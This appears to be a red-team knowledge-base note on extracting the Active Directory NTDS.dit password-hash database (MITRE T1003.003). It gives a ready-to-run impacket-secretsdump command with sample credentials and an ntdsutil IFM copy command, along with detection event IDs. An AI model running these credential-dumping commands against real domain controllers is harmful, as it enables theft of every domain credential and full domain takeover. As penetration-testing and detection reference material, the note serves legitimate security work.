---
note_id: AD-3-08
title: "NTDS.dit extraction"
type: technique
phase: cred
mitre: [T1003.003]
impact_tier: tier-0
state_modifying: false
tools: [impacket, certsync]
canvas_node_id: 4cc8d258bbe4
tags: [active-directory, technique, phase/cred, mitre/T1003.003, tier-0]
---

# NTDS.dit extraction

**MITRE:** `T1003.003`  |  **Phase:** `cred`  |  **Tools:** `impacket`, `certsync`
> **Detection:** 4662 on the NTDS object; VSS shadow-copy events on a DC.

---

### Affected object / attribute
**`NTDS.dit`** on a DC.

### Concept (deep)
`NTDS.dit` contains every domain hash. Extract via VSS/`ntdsutil` on a DC, or remotely via `secretsdump` (DRSUAPI/VSS).

### Commands
```bash
# ── Remote secretsdump ───────────────────────────────────────────────
impacket-secretsdump corp.local/administrator:'Password123!'@10.10.10.5 -just-dc-ntds

# ── On DC: ntdsutil IFM ──────────────────────────────────────────────
ntdsutil "activate instance ntds" "ifm" "create full C:\temp\ifm" quit quit
```

### Detection
VSS creation (**8222**), `ntdsutil` execution (**4688**), **4662** mass reads; Tier-0 DC access control.

---

## Connections
- **Parent MOC:** [[03 - Credential Access]]
- **Upstream / Prerequisites:** [[LSASS memory dumping]] *(DA creds)*, [[SAM - LSA secrets dump]] *(DC secrets)*
- **Downstream / Next Steps:** [[M3 - Harvested Secrets]] *(all domain hashes)*
- **Related Concepts:** [[DCSync]], [[LSASS memory dumping]], [[SAM - LSA secrets dump]]
- **Tools Used:** [[impacket]], [[certsync]]
- **Visual Map:** [[AD.canvas]]
